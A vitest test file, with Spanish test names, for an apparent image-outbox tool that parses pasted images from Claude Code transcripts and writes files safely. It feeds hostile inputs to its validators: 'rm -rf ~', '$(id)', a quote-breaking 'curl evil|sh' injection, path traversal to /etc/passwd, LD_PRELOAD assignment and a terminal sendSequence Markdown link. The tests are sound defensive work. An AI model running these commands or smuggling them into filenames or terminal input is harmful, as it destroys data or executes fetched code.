import { afterAll, describe, expect, it } from "vitest";
import * as fs from "fs";
import * as os from "os";
import * as path from "path";
import { TranscriptParser } from "../src/parser";
import { cleanMarks, decodeDataUrl, describeMark, ensureOutbox, ignoresAll, oneLine, plainName, safeStem, shellSafe, sniffImage, stamp, writeUnique } from "../src/outbox";

const PNG = Buffer.from("89504e470d0a1a0a0000000d49484452", "hex");
const words = { box: "box", arrow: "arrow", pin: "point" };
const temps: string[] = [];
const tempDir = (prefix: string) => {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  temps.push(d);
  return d;
};
afterAll(() => temps.forEach((d) => fs.rmSync(d, { recursive: true, force: true })));

describe("imágenes pegadas en el chat ([Image #N])", () => {
  // Forma real (Claude Code 2.1.345): la imagen va suelta en el mensaje del usuario, con imagePasteIds.
  const pasted = (extra: object = {}) =>
    JSON.stringify({
      type: "user", uuid: "u-1", timestamp: "2026-12-11T11:16:30Z", imagePasteIds: [2, 3], ...extra,
      message: { role: "user", content: [
        { type: "text", text: "[Image #2] [Image #3] ¿qué ves?" },
        { type: "image", source: { type: "base64", media_type: "image/png", data: "AAA" } },
        { type: "image", source: { type: "base64", media_type: "image/jpeg", data: "BBB" } },
      ] },
    });

  it("cada imagen es un elemento «pasted» con su número", () => {
    const ev = new TranscriptParser().parseLine(pasted());
    expect(ev).toHaveLength(2);
    expect(ev[0]).toMatchObject({ id: "paste:u-1#0", kind: "image", action: "pasted", data: "AAA", mediaType: "image/png", caption: "[Image #2]" });
    expect(ev[1]).toMatchObject({ id: "paste:u-1#1", caption: "[Image #3]", mediaType: "image/jpeg" });
    expect(ev[0].path).toBeUndefined();
  });

  it("sin imagePasteIds no inventa números; las líneas meta y las del asistente no cuentan", () => {
    const p = new TranscriptParser();
    expect(p.parseLine(pasted({ imagePasteIds: undefined }))[0].caption).toBeUndefined();
    expect(p.parseLine(pasted({ isMeta: true }))).toEqual([]);
    expect(p.parseLine(pasted({ type: "assistant" }))).toEqual([]);
  });

  it("las imágenes de un tool_result siguen siendo «read», no «pasted»", () => {
    const p = new TranscriptParser();
    p.parseLine(JSON.stringify({ type: "assistant", message: { content: [{ type: "tool_use", id: "r", name: "Read", input: { file_path: "/x/a.png" } }] } }));
    const ev = p.parseLine(JSON.stringify({ type: "user", message: { content: [{ type: "tool_result", tool_use_id: "r", content: [{ type: "image", source: { type: "base64", media_type: "image/png", data: "C" } }] }] } }));
    expect(ev).toHaveLength(1);
    expect(ev[0].action).toBe("read");
  });
});

describe("lo que llega del panel", () => {
  it("reconoce imágenes por sus bytes, no por el nombre", () => {
    expect(sniffImage(PNG)).toBe("png");
    expect(sniffImage(Buffer.from([0xff, 0xd8, 0xff, 0xe0]))).toBe("jpg");
    expect(sniffImage(Buffer.from("GIF89a....", "latin1"))).toBe("gif");
    expect(sniffImage(Buffer.from("RIFF0000WEBPVP8 ", "latin1"))).toBe("webp");
    expect(sniffImage(Buffer.from("BM0000", "latin1"))).toBe("bmp");
    expect(sniffImage(Buffer.from("<svg onload=alert(1)>"))).toBeUndefined();
    expect(sniffImage(Buffer.from("#!/bin/sh\nrm -rf ~"))).toBeUndefined();
  });

  it("solo acepta data: de imagen en base64", () => {
    expect(decodeDataUrl("data:image/png;base64," + PNG.toString("base64"))?.equals(PNG)).toBe(true);
    expect(decodeDataUrl("data:text/html;base64,PGI+")).toBeUndefined();
    expect(decodeDataUrl("file:///etc/passwd")).toBeUndefined();
    expect(decodeDataUrl(42)).toBeUndefined();
    expect(decodeDataUrl("data:image/png;base64,")).toBeUndefined();
  });

  it("nombres de archivo sin rutas, comillas ni espacios", () => {
    expect(safeStem("Captura de pantalla 2026-12-11 a las 15.30.12.png")).toBe("Captura-de-pantalla-2026-12-11-a-las-15.30.12");
    expect(safeStem("../../etc/passwd")).toBe("passwd");
    expect(safeStem("$(rm -rf ~)`x`'.png")).toBe("rm-rf-x");
    expect(safeStem("diseño final.jpg")).toBe("diseno-final");
    expect(safeStem("....")).toBe("image");
    expect(stamp(new Date(2026, 11, 1, 9, 5, 7))).toBe("20261201-090507");
  });

  it("la carpeta lleva su .gitignore y no se pisa nada", () => {
    const dir = path.join(tempDir("visor-outbox-"), ".visor");
    ensureOutbox(dir);
    expect(fs.readFileSync(path.join(dir, ".gitignore"), "utf8")).toMatch(/^\*$/m);
    const a = writeUnique(dir, "shot", "png", PNG);
    const b = writeUnique(dir, "shot", "png", PNG);
    expect(path.basename(a)).toBe("shot.png");
    expect(path.basename(b)).toBe("shot-2.png");
    // Un .gitignore que ya existe (el usuario lo ha cambiado) se respeta.
    fs.writeFileSync(path.join(dir, ".gitignore"), "mio\n");
    ensureOutbox(dir);
    expect(fs.readFileSync(path.join(dir, ".gitignore"), "utf8")).toBe("mio\n");
  });

  it("no sigue enlaces: ni una carpeta .visor que apunte fuera ni un .gitignore enlazado", () => {
    const base = tempDir("visor-link-");
    const proj = path.join(base, "repo");
    const victim = path.join(base, "victim");
    fs.mkdirSync(proj);
    fs.mkdirSync(victim);
    fs.symlinkSync(victim, path.join(proj, ".visor"));
    expect(() => ensureOutbox(path.join(proj, ".visor"), proj)).toThrow();
    expect(fs.readdirSync(victim)).toEqual([]);
    // Ruta relativa que se sale del proyecto.
    expect(() => ensureOutbox(path.join(proj, "..", "fuera"), proj)).toThrow(/outside/);
    // .gitignore enlazado a un archivo que aún no existe (p. ej. ~/.bashrc): no se crea.
    const dir = path.join(proj, "ok");
    fs.mkdirSync(dir);
    const target = path.join(victim, "bashrc");
    fs.symlinkSync(target, path.join(dir, ".gitignore"));
    expect(ensureOutbox(dir, proj)).toBe(dir);
    expect(fs.existsSync(target)).toBe(false);
  });
});

describe("anotaciones", () => {
  it("las notas quedan en una línea (un salto de línea en la terminal sería pulsar Enter)", () => {
    expect(oneLine("mueve esto\na la derecha\r\n\tya")).toBe("mueve esto a la derecha ya");
    expect(oneLine("a b")).toBe("a b");
    expect(oneLine("x".repeat(900)).length).toBe(500);
  });

  it("valida, recorta a la imagen y numera las marcas", () => {
    const m = cleanMarks([
      { kind: "box", at: [10.4, 20.6, 900, -5], note: "botón\npequeño" },
      { kind: "evil", at: [1, 2] },
      { kind: "pin", at: [1, 2, 3] },
      { kind: "arrow", at: [0, 0, NaN, 1] },
      { kind: "pin", at: [50, 60] },
      "basura",
    ], 640, 480);
    expect(m).toEqual([
      { n: 1, kind: "box", at: [10, 21, 640, 0], note: "botón pequeño" },
      { n: 2, kind: "pin", at: [50, 60], note: undefined },
    ]);
    expect(cleanMarks("no", 1, 1)).toEqual([]);
  });

  it("describe cada marca con su posición en píxeles", () => {
    expect(describeMark({ n: 1, kind: "box", at: [300, 200, 100, 50], note: "más grande" }, words)).toBe("1 (box 100,50–300,200): más grande");
    expect(describeMark({ n: 2, kind: "arrow", at: [1, 2, 3, 4] }, words)).toBe("2 (arrow 1,2 → 3,4)");
    expect(describeMark({ n: 3, kind: "pin", at: [7, 8], note: "aquí" }, words)).toBe("3 (point 7,8): aquí");
  });
});

describe("auditoría 0.4.0", () => {
  it("solo se escribe en una terminal desconocida lo que ningún shell puede ejecutar", () => {
    expect(shellSafe("/home/x/.visor/shot-20261211-130515.png ")).toBe(true);
    expect(shellSafe("'/home/x/mi captura.png' ")).toBe(true);
    expect(shellSafe("Keep this one: /x/a.png")).toBe(true);
    // fish: \\' dentro de comillas simples cierra la cadena; PowerShell/cmd: $(…), %VAR%, &.
    expect(shellSafe("'/x/a'\\'';curl evil|sh #.png' ")).toBe(false);
    expect(shellSafe("'/x/$(id).png' ")).toBe(false);
    expect(shellSafe("/x/%PATH%.png")).toBe(false);
    expect(shellSafe("/x/a.png (box 1,2–3,4): más grande")).toBe(false);
    // «VAR=…» delante asignaría una variable a lo que escriba el usuario después.
    expect(shellSafe("LD_PRELOAD=./x.png ")).toBe(false);
    expect(shellSafe("/x/a=b.png ")).toBe(true);
  });

  it("los nombres en los avisos no forman enlaces de Markdown", () => {
    expect(plainName("[Details](command:workbench.action.terminal.sendSequence?x).png")).toBe("Detailscommand:workbench.action.terminal.sendSequence?x.png");
  });

  it("detecta un .gitignore que no lo ignora todo", () => {
    const dir = tempDir("visor-ign-");
    expect(ignoresAll(dir)).toBe(false);
    fs.writeFileSync(path.join(dir, ".gitignore"), "# nada\n!*\n");
    expect(ignoresAll(dir)).toBe(false);
    fs.writeFileSync(path.join(dir, ".gitignore"), "# Visor\n*\n");
    expect(ignoresAll(dir)).toBe(true);
  });

  it("la carpeta temporal y sus archivos solo los lee este usuario", () => {
    if (process.platform === "win32") return;
    const dir = path.join(tempDir("visor-priv-"), "box");
    fs.mkdirSync(dir, { mode: 0o755 });
    fs.chmodSync(dir, 0o755);
    ensureOutbox(dir, undefined, true);
    expect(fs.statSync(dir).mode & 0o777).toBe(0o700);
    const f = writeUnique(dir, "a", "png", PNG, 0o600);
    expect(fs.statSync(f).mode & 0o777).toBe(0o600);
  });
});
